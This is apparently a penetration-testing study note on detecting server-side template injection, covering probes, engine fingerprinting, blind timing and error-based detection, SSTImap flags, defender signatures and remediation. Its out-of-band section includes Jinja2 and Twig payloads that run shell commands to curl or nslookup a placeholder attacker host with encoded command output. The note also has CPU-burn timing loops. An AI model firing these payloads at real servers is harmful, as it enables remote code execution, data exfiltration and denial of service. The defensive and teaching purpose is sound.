# Detecting SSTI

Detecting server-side template injection is a two-part problem — proving that an expression was *evaluated* rather than reflected, and then identifying *which* engine evaluated it — because a payload built for one engine is inert against every other.

> [!warning] Authorised use only
> The probes below cause a remote server to compile and execute attacker-supplied expressions. Some of them deliberately provoke parse errors, and the timing probes deliberately consume CPU. Run them only against systems you own or have explicit written permission to test, and keep the CPU-burn probes off production hosts.

---

## Overview

PortSwigger's Web Security Academy frames SSTI exploitation as three sequential phases: **detect**, **identify**, **exploit**. This note owns the first two. Skipping straight to a payload from a write-up is the most common reason a real SSTI gets reported as "not exploitable" — a Jinja2 object walk fired at a Freemarker target produces a blank response, and a Twig filter gadget fired at Jinja2 raises `No filter named 'filter'`.

The detection sequence, in order:

1. **Find candidate sinks** — anywhere user data ends up in server-rendered output.
2. **Fuzz with a polyglot** to see whether *any* template engine is parsing the input.
3. **Probe with arithmetic** across every delimiter family to prove evaluation and narrow the engine set.
4. **Disambiguate** with a probe whose result differs by host language.
5. **Confirm** with an engine-specific, non-destructive expression.
6. Only then weaponise, using the per-engine note that the identification step pointed you at.

### Where to probe

Reflected query and body parameters are the obvious sinks, but the highest-yield ones are usually elsewhere, because they are rendered asynchronously and rarely tested:

| Sink | Why it is a template |
| --- | --- |
| Display name, bio, signature, company name | Substituted into e-mail and notification templates |
| Invoice / order fields | Rendered into PDF generators, which are almost always template-driven |
| Custom-block, snippet, or "layout" fields in a CMS | Twig/Liquid/Smarty compilation is the *feature* |
| Webhook and integration payload fields | Rendered into outbound message templates |
| Filenames and upload metadata | Interpolated into report headers |
| `Host`, `User-Agent`, `Referer`, `X-Forwarded-For` | Rendered into error pages and admin dashboards |
| Search terms in "no results for X" pages | Classic plaintext-context sink |
| Error and 404 pages | Frequently built by string concatenation |

---

## Plaintext context vs code context

PortSwigger distinguishes two positions your input can occupy, and they need different probes.

**Plaintext context** — your input is concatenated into the template as literal text. Probe directly with arithmetic:

```http
GET /search?q=%7B%7B7*7%7D%7D HTTP/1.1
Host: target.example
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8

<h2>No results for 49</h2>
```

**Code context** — your input is already *inside* a template expression, for example `{{ greeting_for(name) }}`. Arithmetic alone renders nothing useful; you must first close the expression you are inside, then open your own:

```http
GET /profile?nick=%7D%7D%7B%7B7*7%7D%7D%7B%7B HTTP/1.1
Host: target.example
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8

<h1>Welcome, 49</h1>
```

A useful intermediate test for code context is to inject only the closing delimiter (`}}` or `%>`). If the response changes shape or throws a template syntax error while a benign value does not, you are in a code context even though `{{7*7}}` looked inert.

---

## Step 1 — the polyglot probe

Send a single string designed to break out of, or provoke an error in, as many engines and literal contexts as possible at once:

```text
${{<%[%'"}}%\
```

Byte by byte, this is deliberate:

| Fragment | Targets |
| --- | --- |
| `${` | Freemarker, JSP EL, Thymeleaf, Java Unified EL |
| `{{` | Jinja2, Twig, Nunjucks, Handlebars, Liquid, Angular |
| `<%` | ERB, EJS, JSP scriptlets, ASP |
| `[%` | Template Toolkit (Perl) |
| `%'"` | Unbalanced quotes to force a parse error inside string literals |
| `}}` | Closes the `{{` families so a partially valid expression is produced |
| `%\` | Trailing backslash to break escaping and string termination |

Interpretation:

- **Template or parse error in the response** (a stack trace, a 500, a "syntax error" string) → an engine is compiling your input. This is the strongest early signal.
- **Partial or mangled reflection** — some characters missing, others transformed — → the input passed through a template compiler or an escaper.
- **Byte-for-byte reflection** → no engine is parsing it in this sink; move on, or reconsider the context.

The polyglot is a *fuzzing* aid, not a proof. Always follow it with Step 2.

---

## Step 2 — math probes across delimiter families

Different engines use different delimiters, so a single `{{7*7}}` under-reports badly. Send the whole family:

```text
{{7*7}}        -> 49   (Jinja2, Twig, Nunjucks, Handlebars-ish)
${7*7}         -> 49   (Freemarker, Thymeleaf preprocessing, JSP EL)
${{7*7}}       -> 49   (some EL contexts)
#{7*7}         -> 49   (Ruby ERB-ish, Thymeleaf)
<%= 7*7 %>     -> 49   (ERB, EJS, JSP)
{7*7}          -> 49   (Smarty older)
*{7*7}         -> 49   (Thymeleaf)
@(7*7)         -> 49   (Razor / .NET)
```

A returned `49` — not the literal `{{7*7}}` — confirms server-side evaluation.

Practical notes:

- **Use operands that cannot occur naturally.** `7*7` → `49` is fine, but on a page that already contains numbers, prefer something distinctive such as `{{1337*1337}}` → `1790569`; a page that echoes `49` for unrelated reasons will not echo `1790569`.
- **Watch for arithmetic that is *not* SSTI.** Some search and filter endpoints legitimately evaluate simple expressions. Confirm with a second, structurally different probe before escalating.
- **Send each delimiter family separately.** A single request containing all eight is more likely to be blocked by a WAF, and a parse error from one family can suppress the rendering of another.
- **URL-encode the braces.** `%7B%7B7*7%7D%7D` avoids proxy and framework mangling; [[Burp-Suite]] Repeater with "URL-encode key characters" enabled handles this automatically.
- **Test in the response body *and* in headers.** Reflection into `Location:`, `Set-Cookie:`, or a `Content-Disposition` filename counts.

---

## Step 3 — string-multiplication disambiguation

Jinja2 and Twig share the `{{ }}` delimiter, so Step 2 cannot separate them. This probe can, because it depends on the *host language's* type coercion rules:

```text
{{7*'7'}}
```

- **`7777777`** → **Jinja2** (Python: `int * str` repeats the string seven times)
- **`49`** → **Twig** (PHP coerces the string `'7'` to the integer `7`)
- an error, or neither result → one of the other `{{ }}` engines (Nunjucks, Handlebars, Liquid, Smarty 3)

Both behaviours were reproduced directly: on Jinja2 3.1.6 / CPython 3.13.14, `{{7*'7'}}` renders `7777777`; PortSwigger documents the Twig result as `49`.

> [!caution] Do not stop at one probe
> PortSwigger's own guidance is explicit that it is *"important not to jump to conclusions based on a single successful response"*. `{{7*7}}` returning `49` narrows the field to roughly five engines; it identifies none of them.

Two more cheap disambiguators once you are in the `{{ }}` family:

```text
{{'a'~'b'}}     -> ab   in BOTH Jinja2 and Twig — this probe is useless for splitting them
{{_self}}       -> a template NAME (Twig >= 2.0) or an object (Twig 1.x); empty in Jinja2
{{config}}      -> a Flask config mapping (Jinja2 under Flask); empty otherwise
{{constant('PHP_VERSION')}}  -> a PHP version string; core Twig function, absent in Jinja2
```

---

## Step 4 — the identification decision flow

```text
Does {{7*7}} render 49?
├── YES
│   ├── {{7*'7'}} == 7777777  -> Jinja2 (Python)
│   ├── {{7*'7'}} == 49       -> Twig (PHP)
│   └── neither / {%...%}     -> Nunjucks / Handlebars / Smarty3
└── NO (try ${...} / <%= %> / #{})
    ├── ${7*7} == 49
    │   ├── ${"z".join("ab")} works / freemarker errors -> Freemarker (Java)
    │   ├── #set($x=7*7) syntax accepted               -> Velocity (Java)
    │   └── *{7*7} / #{7*7} also fire                  -> Thymeleaf (Java/Spring)
    ├── <%= 7*7 %> == 49        -> ERB (Ruby) / EJS (Node) / JSP
    └── {7*7} == 49             -> Smarty (PHP)
```

Walking each branch in depth:

**Left branch — `{{ }}` evaluated.** After `{{7*'7'}}`, confirm rather than assume:

- *Jinja2 suspected* → `{{ self._TemplateReference__context.keys()|list }}` returns the context keys, and every Jinja2 render includes `range, dict, lipsum, cycler, joiner, namespace`. Under Flask you will also see `url_for, get_flashed_messages, config, request, session, g`. Continue at [[SSTI-in-Jinja2]].
- *Twig suspected* → `{{_self}}` returns the template name on Twig ≥ 2.0 (the changelog for 2.0.0 records *"changed `_self` variable to return the current template name"*), or an object on 1.x. That single probe fixes your gadget family. Continue at [[SSTI-in-Twig]].
- *Neither* → try Nunjucks (`{{range.constructor}}` resolves), Handlebars (`{{7*7}}` reflects *literally* because Handlebars is logic-less and does not evaluate arithmetic — a literal reflection alongside working `{{#each}}` blocks is itself the fingerprint), or Smarty 3 (`{$smarty.version}`). Continue at [[SSTI-in-Handlebars]] or [[SSTI-in-Smarty]].

**Right branch — `${ }` evaluated.** This is Java territory, and the three engines are separated by which *statement* syntax they accept:

- *Freemarker* → `${"z".join("ab")}` behaves like a Java `String` method call, and malformed `<#...>` directives produce a `freemarker.core.ParseException`. Continue at [[SSTI-in-Freemarker]].
- *Velocity* → `#set($x=7*7)$x` renders `49`; Velocity is the only one of the three using `#set` / `$var`. Continue at [[SSTI-in-Velocity]].
- *Thymeleaf* → `*{7*7}` (selection expression) and `#{7*7}` (message expression) also evaluate, alongside `${ }`. Thymeleaf is the only engine where all three delimiter forms fire. Continue at [[SSTI-in-Thymeleaf]].

**`<%= %>` evaluated.** Separate Ruby from Node from Java: `<%= 7*7 %>` plus `<%= RUBY_VERSION %>` → ERB ([[SSTI-in-ERB]]); `<%= process.version %>` → EJS; `<%= System.getProperty("java.version") %>` → JSP.

**`{7*7}` evaluated.** Smarty. Confirm with `{$smarty.version}`, which returns the exact Smarty version and therefore tells you whether the legacy `{php}` tag is still available. Continue at [[SSTI-in-Smarty]].

---

## Step 5 — error-message fingerprints

Engine-specific error messages and stack traces are the fastest fingerprint of all, and they cost one deliberately malformed request. Send an unbalanced delimiter (`{{`, `${`, `<%`, `{`) and read what comes back:

| String in the response | Engine |
| --- | --- |
| `jinja2.exceptions.TemplateSyntaxError`, `jinja2/environment.py`, `UndefinedError` | Jinja2 |
| `Twig\Error\SyntaxError`, `Twig_Error_Syntax`, `vendor/twig/twig/src/` | Twig |
| `freemarker.core.ParseException`, `FreeMarker template error` | Freemarker |
| `org.apache.velocity`, `ParseErrorException` | Velocity |
| `org.thymeleaf.exceptions.TemplateProcessingException`, `SpelEvaluationException` | Thymeleaf / Spring EL |
| `Smarty_Internal_`, `Smarty error`, `SmartyCompilerException` | Smarty |
| `(erb):1:in`, `ERB::Util`, `SyntaxError` with an `.erb` path | ERB |
| `nunjucks`, `Template render error` | Nunjucks |
| `Handlebars.registerHelper`, `Parse error on line` | Handlebars |

Grep the raw response for the lowercase tokens `jinja2`, `twig`, `freemarker`, `velocity`, `smarty`, `org.thymeleaf`, `nunjucks`, and `erb`. In [[Burp-Suite]], a Logger++ filter or an Intruder grep-match rule on those tokens turns this into a one-pass check across every parameter.

---

## Blind and deferred detection

When the rendered output never reaches you — an e-mail template, a generated PDF fetched later, an asynchronous job, an admin-only dashboard — evaluation must be confirmed indirectly.

**Timing.** Ask the engine to do measurable work. On the authoring host (Jinja2 3.1.6 / CPython 3.13.14) the following were timed directly:

```jinja2
{% for i in range(150000000) %}{% endfor %}                         {# ~3.1 s  #}
{% for i in range(100000) %}{% for j in range(10000) %}{% endfor %}{% endfor %}   {# ~20.3 s #}
```

Scale the iteration count to the target's hardware, and always run a baseline request first. The Twig equivalent uses a range literal:

```twig
{% for i in 1..150000000 %}{% endfor %}
```

Be careful: these are a denial-of-service risk on a shared or production host. Prefer the smallest delay that is statistically distinguishable from the baseline, and repeat it three times rather than pushing the iteration count higher.

> [!note] A heavy expression is not always slow
> The frequently quoted "timing probe" `{{ ''.__class__.__mro__[1].__subclasses__() }}` completed in **0.001 s** when measured — `__subclasses__()` is a cheap C-level call. It is an excellent *enumeration* payload and a poor *timing* payload.

**Out-of-band.** Once evaluation is confirmed, an OOB callback proves execution and carries data out:

```jinja2
{{ lipsum.__globals__.os.popen('nslookup $(whoami).ATTACKER.oast.site').read() }}
{{ lipsum.__globals__.os.popen('curl http://ATTACKER/$(id|base64 -w0)').read() }}
```

```twig
{{['nslookup $(whoami).ATTACKER.oast.site']|filter('system')}}
```

A DNS interaction is the most reliable channel because egress DNS is permitted far more often than arbitrary outbound HTTP. Burp Collaborator, `interactsh`, or any OAST domain works.

**Second-order rendering.** If the sink is an e-mail or PDF, you may need to trigger the render yourself (request a password reset, place an order, export a report) and then retrieve the artefact. Store a distinctive marker such as `{{1337*1337}}` in the field and grep the artefact for `1790569`.

---

## Error-based and boolean error-based blind detection ("Successful Errors")

Vladislav Korchagin's research (published via the `SSTImap` project README, and implemented in `SSTImap` v1.3.0) adds two further blind-detection techniques that sit alongside the timing and out-of-band probes above. Both are deliberately restricted to **expression-context payloads only** — no statements, no `raise`/`throw`, no ternary operators — because template parsers frequently reject anything beyond a bare expression, which is exactly the constraint most of the payloads earlier on this page already respect.

### Error-Based SSTI

The idea mirrors SQLi's `CONVERT(INT, …)` error-based extraction: reflect command or probe output *through the engine's own error message* rather than through normal rendering. Because template engines print their compile/runtime errors with far more detail than a typical application error page, an expression that is *guaranteed* to throw — while embedding your target string inside the thrown value — turns any error-visible endpoint into a full-content oracle, not just a boolean one.

| Engine | Error-triggering expression | Why this one |
| --- | --- | --- |
| Python (generic) | `getattr("", OUTPUT)` | Unbounded output length, unlike numeric-conversion tricks that truncate |
| Jinja2 | `{{cycler.__init__.__globals__.__builtins__.getattr("", OUTPUT)}}` or `{% include OUTPUT %}` | Reaches Python's `getattr` error text, or forces a "template not found" error naming `OUTPUT` |
| PHP | `call_user_func(OUTPUT)` | Throws a **Fatal Error** (halts and prints) rather than a suppressed `Warning` — `fopen()`/`include` were rejected for exactly this reason |
| Twig (old) | `registerUndefinedFilterCallback("shell_exec")` + `getFilter` | Legacy callback-registration API |
| Twig (new) | `\|map("call_user_func")` on a `{cmd: "shell_exec"}` dict | Current API equivalent |
| SpEL | `"".getClass().forName('java.lang.Integer').valueOf(OUTPUT)` | Forces a `NumberFormatException` embedding `OUTPUT` |
| OGNL | `OUTPUT/0` | Division-by-zero, embeds the dividend in the error |
| Freemarker | `${OUTPUT?new()}` | `?new` built-in on a non-class-name string |
| Velocity | `#include(OUTPUT)` | File-not-found error naming `OUTPUT` |
| Ruby | `File.read(OUTPUT)` | `Errno::ENOENT` embeds the path |
| Node.js | `require(OUTPUT)` or `""["x"][OUTPUT]` | `Cannot find module` embeds the argument |
| Elixir | `[1,2][OUTPUT]` | `ArgumentError` embeds the index |

Prefix the extracted output with an "invalidating string" such as `Y:/A:/` before feeding it into the error-triggering expression, so that even a plausible-looking leaked value still throws — this confirms the technique is actually firing rather than coincidentally matching an unrelated error.

### Boolean Error-Based Blind SSTI

Where full error-message reflection is not visible, `1/(OUTPUT)` still distinguishes true from false: a truthy `OUTPUT` coerces to `1` and the division succeeds silently; a falsy `OUTPUT` coerces to `0` and throws a division-by-zero error. As a house rule, arrange the probe so the error fires on the **negative** branch — this avoids confusing a probe-triggered error with an unrelated one, since "no error" is otherwise ambiguous between "condition true" and "nothing happened at all."

Because a single differential is fragile, use **two near-identical detection-pair payloads**: the minimal difference between the pair neutralises WAF-injected noise, and running the pair twice (with a discarded first request) neutralises transient failures. Compare roughly a dozen response parameters — status code, timing, content length, and headers — with a small tolerance (SSTImap uses 5%) rather than an exact match.

A simpler, fully language-agnostic variant needs no engine-specific syntax at all: compare a valid arithmetic expression against a deliberately scrambled-bracket one, e.g. `(3*4/2)` (valid, evaluates) versus `3*)2(/4` (syntax error in essentially every language) — if the response differs between the two, an interpreter is present, before you have identified which one.

### Real-world cases these techniques resolved

- **expr-eval CVE-2025-13204** (a Discord no-code bot builder) — successful `Object.getOwnPropertyDescriptor`/constructor-access RCE payloads normally coerce silently to `NaN` on success, giving no visible signal; Error-Based extraction works because a *failed* attempt substitutes the full JavaScript error text into the response instead.
- **JSONPath Plus CVE-2025-1302** (< 10.3.0) — a function-constructor RCE reachable only through an extended JSONPath condition syntax with no natural rendering path back to the attacker; the original PoC needed an `@root`-write side channel that "heavily limits exploitable injection contexts." Error-Based detection made the vulnerability reachable and confirmable anywhere the expression is evaluated, not only where a write side channel exists.
- **Twig CVE-2022-23614** (sandbox escape) — the sandbox's `|sort` filter invokes an attacker-named PHP function as the comparator callback; both the Boolean-Error-Based-Blind variant (using array-ordering results as the boolean signal) and the Error-Based variant (capturing `system()`/`passthru()` output directly via `ob_start()` + `ob_end_flush()` callback chaining) were demonstrated against it.
- **Dust.JS** — an abandoned templating engine previously assumed "permanently blind" for any version past the 2015-era `dustjs-helpers` RCE. Error-Based probing was used purely for black-box reconnaissance and discovered a `context.global` variable holding live template variables, without needing the old RCE gadget at all.

`SSTImap` v1.3.0 supports four Code Injection exploitation techniques in total, including these two; the narrower engine-specific payload set beyond what is summarised here lives in the project's separate "extra modules" repository rather than in the main tool.

---

## Distinguishing SSTI from its neighbours

| Observation | Most likely | Distinguishing test |
| --- | --- | --- |
| Payload string reflected verbatim, executes in the browser | XSS | View source: the literal payload is present, unevaluated. See [[Cross-Site-Scripting(XSS)]]. |
| `{{7*7}}` → `49` in the rendered HTML | SSTI | The expression was evaluated *before* the response was built; `curl` (no JavaScript) still shows `49`. |
| `{{7*7}}` → `49` only in the browser, not in `curl` | Client-side template injection (AngularJS, Vue) | Fetch with `curl`; if the raw body still contains `{{7*7}}`, the evaluation is client-side. |
| `${7*7}` → `49` in a Java app, with `SpelEvaluationException` in errors | Expression-language injection | Often reachable outside templates entirely (parameter binding, `@Value`). |
| Arbitrary code runs but no template syntax is involved | Code or command injection | See [[Code-Injection]] and [[OS-Command-Injection]]. |

---

## Automation

`SSTImap` is installed on the authoring host; the flags below are quoted from its real `--help` output (**version 1.3.3.7**):

```bash
command -v sstimap                                             # /usr/bin/sstimap
sstimap -V                                                     # SSTImap version 1.3.3.7

sstimap -u 'https://target.example/page?name=test'             # detect on a GET parameter
sstimap -u 'https://target.example/' -H 'X-Custom: *'          # '*' marks the injection point
sstimap -u 'https://target.example/page?name=test' -P QB       # points: Q(uery) B(ody) H(eaders) C(ookies)
sstimap -u 'https://target.example/page?name=test' -r RET      # techniques: R(endered) E(rror) B(oolean) T(ime)
sstimap -u 'https://target.example/page?name=test' -l 5        # escaping level 1-5 (default 1), for code contexts
sstimap -u 'https://target.example/page?name=test' -e jinja2   # force/constrain the engine list ('*' = all)
sstimap -u 'https://target.example/page?name=test' --blind-delay 4 --verify-blind-delay 30
sstimap -u 'https://target.example/page?name=test' -p http://127.0.0.1:8080 --log-response
```

`--module list` prints the available engine modules; `--generic` adds generic-engine payloads to detect more contexts; `--legacy` re-enables payloads that no longer work against current engine versions. Detailed exploitation flags (`--os-shell`, `--tpl-shell`, `--upload`, `--reverse-shell`) are covered in [[SSTI-Tooling]], which also covers the older `tplmap`.

Automation is a second pass, not a first one: scanners miss code contexts, non-standard delimiters, and second-order sinks. Probe by hand first, then let the tool confirm and weaponise.

---

## Impact

| What detection yields | Consequence |
| --- | --- |
| Confirmed expression evaluation | Establishes the vulnerability class regardless of whether RCE is reached |
| Identified engine and version | Selects the correct gadget chain; the difference between "not exploitable" and "critical" |
| Context knowledge (plaintext vs code) | Determines whether a breakout sequence is required |
| Framework globals leaked during probing | `{{config}}` under Flask, `{{ dump() }}` under Twig — frequently a High finding on its own |
| Blind confirmation via OOB | Proves server-side execution in sinks that never return output |

---

## Detection

Defenders should treat the probe traffic above as the signature.

- **Log template-engine errors.** Any occurrence of `TemplateSyntaxError`, `Twig\Error\SyntaxError`, `freemarker.core.ParseException`, `ParseErrorException`, `TemplateProcessingException`, or `SmartyCompilerException` in an application log means user input reached a template compiler. Alert on the first one, not the hundredth.
- **Match the probe corpus in request data.** `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `#{7*7}`, `*{7*7}`, `@(7*7)`, `{7*7}`, and the polyglot `${{<%[%'"}}%\`. These strings have no legitimate use in user-submitted text, so the false-positive rate is very low.
- **Match gadget tokens**, which are far more specific than the probes: `__class__`, `__mro__`, `__subclasses__`, `__globals__`, `__builtins__`, `__import__`, `lipsum`, `cycler`, `_self.env`, `registerUndefinedFilterCallback`, `freemarker.template.utility.Execute`, `T(java.lang.Runtime)`, `$smarty.version`, `{php}`.
- **Alert on sandbox violations.** `jinja2.sandbox.SecurityError` and `Twig\Sandbox\SecurityError` are the highest-fidelity SSTI signals that exist — a benign user never triggers one.
- **Watch process trees.** A web worker (`gunicorn`, `uwsgi`, `php-fpm`, `java`, `puma`, `node`) spawning `sh`, `curl`, `wget`, `nslookup`, or `dig` is the post-exploitation tell. Most rendering tiers should never fork.
- **Watch egress DNS.** Long, high-entropy, or base32/base64-looking labels under a single external domain is the standard blind-SSTI exfiltration pattern.
- **Detect the timing probes** as an availability signal: a single request pinning a worker's CPU for seconds is anomalous in its own right.

---

## Remediation

Detection findings map to one structural fix and several defence-in-depth layers.

1. **Never build template source from user input.** Bind user values as context data — `render_template("t.html", name=name)`, `$twig->createTemplate('Hello {{ name }}')->render(['name' => $input])`. Every probe on this page returns a literal string against a correctly written application, so the fix also eliminates the detectability.
2. **Ban the dynamic-template APIs in review and lint.** `render_template_string`, `jinja2.Template(...)` on non-literals, `Twig\Environment::createTemplate`, `template_from_string`, `new Template(...)` from request data, and any `+`/`%`/`.format()`/f-string/interpolation feeding a template argument.
3. **Where user-authored templates are a product requirement, sandbox them** — Jinja2 `SandboxedEnvironment`, Twig's sandbox with a strict `SecurityPolicy`, Freemarker's restrictive `TemplateClassResolver`, Velocity's `SecureUberspector` — and validate the input as well, because sandboxes have documented escapes. See [[SSTI-Sandbox-Escapes]].
4. **Suppress stack traces in production.** The error-fingerprint step in this note depends entirely on the engine name reaching the attacker. Generic error pages plus server-side logging removes the fastest identification channel.
5. **Do not rely on blocking `{{`, `${`, or `<%`.** Delimiter blocklists are trivially bypassed (case, encoding, code contexts, alternative delimiter families) and break legitimate content. Use them as a detection signal only, never as the control — and when you do write the rule, test it against the full delimiter family rather than `{{7*7}}` alone.

The remaining hardening layers — least-privilege and segmented renderers, secrets kept out of the template context, engine patching — are covered once in [[Server-Side-Template-Injection(SSTI)]] rather than repeated here.

---

## References

- [PortSwigger — Server-side template injection](https://portswigger.net/web-security/server-side-template-injection)
- [PortSwigger Research — Server-Side Template Injection: RCE for the modern webapp (James Kettle)](https://portswigger.net/research/server-side-template-injection)
- [OWASP Web Security Testing Guide — Testing for Server-Side Template Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/18-Testing_for_Server-side_Template_Injection)
- [SSTImap](https://github.com/vladko312/SSTImap)
- [tplmap](https://github.com/epinna/tplmap)
- [PayloadsAllTheThings — Server Side Template Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection)
- [CWE-1336: Improper Neutralization of Special Elements Used in a Template Engine](https://cwe.mitre.org/data/definitions/1336.html)
- [vladko312/Research_Successful_Errors — Successful Errors: New Code Injection and SSTI Techniques](https://github.com/vladko312/Research_Successful_Errors)

---

## Related

- [[Server-Side-Template-Injection(SSTI)]] — hub note covering the SSTI class, the engine landscape, and every note in this folder.
- [[SSTI-in-Jinja2]] — where the Python branch of the decision flow leads.
- [[SSTI-in-Twig]] — where the PHP `{{ }}` branch leads.
- [[SSTI-in-Freemarker]] — where `${7*7}` plus a `freemarker.core.ParseException` leads.
- [[SSTI-in-Velocity]] — where `#set($x=7*7)$x` leads.
- [[SSTI-in-Thymeleaf]] — where `${ }`, `*{ }`, and `#{ }` all firing leads.
- [[SSTI-in-Smarty]] — where `{7*7}` and `{$smarty.version}` lead.
- [[SSTI-in-ERB]] — where `<%= 7*7 %>` on a Ruby stack leads.
- [[SSTI-in-Handlebars]] — where literal `{{7*7}}` reflection alongside working block helpers leads.
- [[SSTI-Sandbox-Escapes]] — the next step when evaluation is confirmed but every gadget is blocked.
- [[SSTI-Tooling]] — SSTImap and tplmap in depth, including the exploitation flags omitted above.
- [[Cross-Site-Scripting(XSS)]] — the class most often confused with SSTI during triage.
- [[Burp-Suite]] — Repeater, Intruder, and Logger++ workflows for running the probe corpus at scale.
